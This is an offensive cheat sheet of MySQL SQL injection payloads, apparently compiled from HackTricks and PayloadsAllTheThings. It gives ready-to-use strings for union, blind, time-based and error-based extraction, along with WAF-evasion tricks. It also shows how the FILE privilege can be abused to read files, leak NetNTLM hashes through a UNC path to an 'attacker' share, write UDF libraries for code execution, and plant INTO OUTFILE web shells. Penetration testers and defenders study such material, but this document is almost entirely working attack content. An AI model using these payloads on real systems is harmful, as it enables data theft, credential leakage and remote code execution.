# MySQL SQL Injection. Source: HackTricks / PayloadsAllTheThings. Includes File-priv -> SSRF/RCE.

## Comments / confirm
`-- ` (space!)  `#`  `/* */`  `/*! ... */`  `/*!32302 10*/` (version-gated).
Confirm: `concat('a','b')  database()  version()  user()  system_user()  @@version  @@datadir  rand()`.

## Useful functions
```
hex(x) / conv(hex(x),16,10)         # hex<->dec (avoid quotes/commas in some WAFs)
substr()/substring()/mid()  ascii()  char(114,101,...)  length()  group_concat()
substring(database(),1,1)=0x72      ascii(substring(database(),1,1))=114     database()=char(...)
group_concat(if(strcmp(table_schema,database()),table_name,null))            # WAF-friendly
```

## Flow (extract)
```
SELECT table_name FROM information_schema.tables WHERE table_schema=database();
SELECT column_name FROM information_schema.columns WHERE table_name="<T>";
SELECT <c1>,<c2> FROM <T>;
SELECT user FROM mysql.user WHERE file_priv='Y';           # users with FILE priv (-> file read/RCE below)
```
Column count: `ORDER BY n` / `UniOn SeLect 1,2,3`. Union extract (mixed case dodges filters):
`UniOn Select 1,2,...,gRoUp_cOncaT(0x7c,table_name,0x7C)+fRoM+information_schema.tables+wHeRe+table_schema=...`

## Blind (one char at a time)
```
substr(version(),X,1)='r'  |  ascii(substr(version(),X,1))=112  |  mid(version(),X,1)='5'
LPAD/RPAD/LEFT/RIGHT(version(),1..len,'1')='asd'...   INSTR('foobar','fo..')=1
```
"Ultimate" multi-context time-based polyglot (Detectify):
`IF(SUBSTR(@@version,1,1)<5,BENCHMARK(2000000,SHA1(0xDE7EC71F1)),SLEEP(1))` wrapped for `"`/`'`/`|` contexts.

## WAF bypass (MySQL)
- **information_schema alternatives**: `mysql.innodb_table_stats`, `sys.x$schema_flattened_keys`,
  `sys.schema_table_statistics`.
- **No commas**: `-1' union select * from (select 1)UT1 JOIN (SELECT table_name FROM mysql.innodb_table_stats)UT2 on 1=1#`
- **Values without column name**: `select (select "","") = (SELECT * from demo limit 1)` (finds col count);
  `select (select 1,'flag')=(SELECT * from demo limit 1)` (brute the value).
- **No spaces**: `/**/` acts as whitespace+comment → `'/**/OR/**/SLEEP(5)--/**/-` (beats `%128s`-style parsers).
- **PREPARE/EXECUTE hex** (stacked): `0); SET @query=0x53454c...; PREPARE stmt FROM @query; EXECUTE stmt;#`
- **FTS BOOLEAN MODE abuse** (`MATCH(col) AGAINST('...' IN BOOLEAN MODE)`): operators `+ - * "" () < > ~`
  run *inside* the quotes → a presence/prefix oracle (`+admin*`) with no quote-break. Enumerate hidden
  strings by prefix expansion; treat redirect=match, error=no-match.
- **Error-based via `updatexml()`** (only errors surfaced): `updatexml(null,concat(0x7e,(SELECT ...),0x7e),null)`
  → value appears in the XPATH error between `~`. Iterate `LIMIT 1 OFFSET N`.

## FILE privilege -> SSRF / RCE (needs `FILE` priv + `secure_file_priv`)
```
SELECT @@global.secure_file_priv;                 # '' = no restriction; a dir = confined; NULL = disabled
SELECT LOAD_FILE('C:\\Windows\\win.ini');         # read local file
SELECT LOAD_FILE('\\\\attacker\\share\\file');    # Windows UNC -> outbound SMB / NetNTLM leak (not full SSRF)
# RCE via loadable function (UDF): write a .so into @@plugin_dir, register, call it
SELECT 0x<hex-encoded-library> INTO DUMPFILE '<plugin_dir>/lib.so';
SELECT @@plugin_dir, @@global.secure_file_priv; SHOW GRANTS;
# INTO OUTFILE web-shell (pre-auth RCE if webroot writable) — pairs with the no-space /**/ trick
# sqlmap: --file-read / --file-write / --udf-inject --shared-lib / --os-shell  (all depend on these prereqs)
```
